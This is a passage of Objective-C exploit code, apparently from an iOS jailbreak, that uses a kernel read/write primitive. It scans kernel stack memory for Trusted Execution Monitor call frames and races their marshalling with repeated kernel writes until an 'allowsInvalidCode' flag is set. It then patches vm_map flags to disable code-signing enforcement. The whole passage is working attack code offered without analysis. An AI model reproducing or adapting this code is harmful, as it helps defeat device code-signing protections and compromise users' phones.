      TXMP1_LOG(@"scanBase(ksBase)=%#llx ssCanon=%#llx valid=%d", (unsigned long long)ksBase, (unsigned long long)ssCanonGlobal, ksBase != 0);
      uint8_t* buf = (uint8_t*)malloc(0x4000);
      uint8_t allowAfter = allow0;
      int hitMode = 3;

      if (ksBase && asType24 != 1) {
          // Phase 1: find Cat-A (c0 == txmAS) txm_call_t stack slots across modes 3 and 4 (1.5s each)
          P1rKey keys[512]; int nk = 0; memset(keys, 0, sizeof(keys));
          uint32_t bestMRate = 0; int bestM = 3;
          for (int mi = 0; mi < 2; mi++) {
              int m = (mi == 0) ? 3 : 4;
              gP1mMode = m; __sync_synchronize();
              usleep(20000);
              uint64_t ops0 = gP1mOps[m];
              uint64_t catAframes = 0;
              struct timespec s0, sn; clock_gettime(CLOCK_MONOTONIC, &s0);
              while (1) {
                  clock_gettime(CLOCK_MONOTONIC, &sn);
                  double el = (double)(sn.tv_sec - s0.tv_sec) + (double)(sn.tv_nsec - s0.tv_nsec) / 1e9;
                  if (el >= 2.0) break;
                  if (krw_kreadbuf(ksBase, buf, 0x4000) != KRWStatusOK) continue;
                  for (uint32_t o = 0x40; o <= 0x3e00; o += 8) {
                      uint64_t csPtr = P1mRd64(buf + o + 8);
                      if (csPtr != ksBase + o + 0xd8) continue;
                      uint64_t pPtr = P1mRd64(buf + o);
                      if ((pPtr & 7) || pPtr < csPtr || (pPtr - csPtr) > 0x50 || ((pPtr - csPtr) & 0xf)) continue;
                      uint32_t pOff = (uint32_t)(pPtr - ksBase);
                      uint32_t csOff = (uint32_t)(csPtr - ksBase);
                      if (pOff + 0x20 > 0x4000 || csOff + 8 > 0x4000 || pOff < 0x100) continue;
                      uint32_t sel = P1mRd32(buf + pOff);
                      uint32_t na = P1mRd32(buf + pOff + 0xc);
                      uint32_t nout = P1mRd32(buf + pOff + 0x10);
                      if (sel < 1 || sel > 56 || sel == 2 || sel == 41 || nout != 0 || na < 1 || na > 5) continue;
                      uint64_t regs0 = P1mRd64(buf + o + 0x18);
                      if (regs0 < 0x1000000ULL || regs0 >= 0xffffff0000000000ULL) continue;
                      uint64_t c0 = P1mRd64(buf + csOff);
                      if (c0 != txmAS) continue;
                      catAframes++;
                      int found = -1;
                      for (int k = 0; k < nk; k++) if (keys[k].o == o && keys[k].pOff == pOff) { found = k; break; }
                      if (found < 0 && nk < 512) {
                          keys[nk].o = o; keys[nk].pOff = pOff; keys[nk].cnt = 1; keys[nk].sel = sel; keys[nk].na = na; nk++;
                      } else if (found >= 0) {
                          keys[found].cnt++;
                      }
                  }
              }
              uint32_t rate = (uint32_t)((double)(gP1mOps[m] - ops0) / 2.0);
              if (rate > bestMRate) { bestMRate = rate; bestM = m; }
              TXMP1_LOG(@"HISTSCAN m=%d catAFrames=%llu opsRate=%u uniqueKeysSoFar=%d", m, (unsigned long long)catAframes, rate, nk);
          }
          qsort(keys, nk, sizeof(P1rKey), P1rCmpKey);
          int nTop = nk < 12 ? nk : 12;
          for (int k = 0; k < nTop; k++) {
              TXMP1_LOG(@"CATKEY %d o=%#x pOff=%#x cnt=%u sel=%u na=%u", k, keys[k].o, keys[k].pOff, keys[k].cnt, keys[k].sel, keys[k].na);
          }

          // Choose best mode by catA yield, or stick with 3 if 4 yielded fewer keys
          gP1mMode = 3; __sync_synchronize();
          usleep(20000);

          // Phase 2: tight cursor-gated pre-marshal race on top Cat-A slots (up to 55s)
          BOOL hit = NO;
          uint64_t rounds = 0, gateHits = 0, writesDone = 0, sel41Seen = 0;
          uint64_t retHist[16]; memset(retHist, 0, sizeof(retHist));
          uint64_t lastRet = 0; uint32_t lastPOff = nTop ? keys[0].pOff : 0;
          struct timespec tsStart, tsNow, tsLog;
          clock_gettime(CLOCK_MONOTONIC, &tsStart); tsLog = tsStart;
          uint64_t qLo = 0x29ULL; // selector=41, failure_code_silent=0

          while (!hit && nTop > 0) {
              rounds++;
              for (int k = 0; k < nTop; k++) {
                  uint32_t o = keys[k].o;
                  uint64_t csPtr = ksBase + o + 0xd8;
                  uint64_t pPtr = ksBase + keys[k].pOff;
                  uint32_t na = keys[k].na;
                  // Read pairA[1] (csPtr slot at A+8) and cursor (A+0x10) together: 16 bytes from ksBase+o+8
                  uint64_t gate2[2] = {0, 0};
                  if (krw_kreadbuf(ksBase + o + 8, gate2, 16) != KRWStatusOK) continue;
                  if (gate2[0] != csPtr) continue;      // pairA csPtr word mismatch -> slot inactive/mismatched
                  if (gate2[1] != csPtr) continue;      // va_list cursor != csPtr -> NOT in pre-marshal window
                  gateHits++;

                  // Cursor == csPtr proves we are strictly inside live pre-marshal window of THIS txm_kernel_call.
                  // Build safe hi qword at P+8: failure_fatal(+8)=0, failure_silent(+9)=1, skip_logs(+10)=1, na(+0xc) unchanged.
                  uint64_t qHi = ((uint64_t)na << 32) | 0x00010100ULL;
                  for (int burst = 0; burst < 6; burst++) {
                      krw_kwrite64_exact_noreadback(pPtr + 8, qHi);
                      krw_kwrite64_exact_noreadback(pPtr, qLo);
                      writesDone += 2;
                  }
                  // Diagnostics: check selector slot and return slot
                  uint64_t pNow = 0; TXMP1Read(pPtr, &pNow, 8);
                  if ((uint32_t)(pNow & 0xffffffffULL) == 41) sel41Seen++;
                  uint64_t retQ = 0; TXMP1Read(pPtr + 0x14, &retQ, 8);
                  lastRet = retQ; lastPOff = keys[k].pOff;
                  uint32_t rcLow = (uint32_t)(retQ & 0xffffULL);
                  if (rcLow < 16) retHist[rcLow]++;

                  uint8_t ab = 0;
                  if (TXMP1Read(txmAS + 0x30, &ab, 1) && (ab & 1)) {
                      hit = YES; allowAfter = ab;
                      TXMP1_LOG(@"RACE HIT! allowsInvalidCode=%u gateHits=%llu writes=%llu rounds=%llu",
                                ab, (unsigned long long)gateHits, (unsigned long long)writesDone, (unsigned long long)rounds);
                      break;
                  }
              }

              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 2.0 || hit) {
                  tsLog = tsNow;
                  uint8_t abNow = 0; TXMP1Read(txmAS + 0x30, &abNow, 1); allowAfter = abNow;
                  TXMP1_LOG(@"RACE t=%.1fs rounds=%llu gateHits=%llu w=%llu sel41Seen=%llu lastRet=%#llx pOff=%#x allow=%u ops=%llu rcHist={%llu %llu %llu %llu %llu}",
                            elapsed, (unsigned long long)rounds, (unsigned long long)gateHits, (unsigned long long)writesDone,
                            (unsigned long long)sel41Seen, (unsigned long long)lastRet, lastPOff, allowAfter, (unsigned long long)gECycles,
                            (unsigned long long)retHist[0], (unsigned long long)retHist[1], (unsigned long long)retHist[2],
                            (unsigned long long)retHist[4], (unsigned long long)retHist[7]);
              }
              if (elapsed >= 55.0) {
                  TXMP1_LOG(@"RACE ended 55s w=%llu gateHits=%llu allowByte=%u", (unsigned long long)writesDone, (unsigned long long)gateHits, allowAfter);
                  break;
              }
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1; __sync_synchronize();
      pthread_join(wth, NULL);
      uint32_t csflagsEnd = 0; TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u csflags=%#x (init=%#x)", allowAfter, csflagsEnd, csflags0);
      free(buf);

      if (allowAfter & 1) {
          uint64_t f8q = TXMP1Read64(map + 0xf8);
          uint64_t newF8 = (f8q | 0x800ULL) & ~0x4ULL;
          TXMP1_LOG(@"vm_map+0xf8 before=%#llx target=%#llx", (unsigned long long)f8q, (unsigned long long)newF8);
          if (f8q != newF8) krw_kwrite64_exact_noreadback(map + 0xf8, newF8);
          TXMP1_LOG(@"vm_map+0xf8 now=%#llx", (unsigned long long)TXMP1Read64(map + 0xf8));
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d allowByte=%u PASS", ds, allowAfter);
      if ((allowAfter & 1) && ds == KRWStatusOK) {
          P1rPostExecAll(map);
      }
      finish(ds == KRWStatusOK);
    });
}
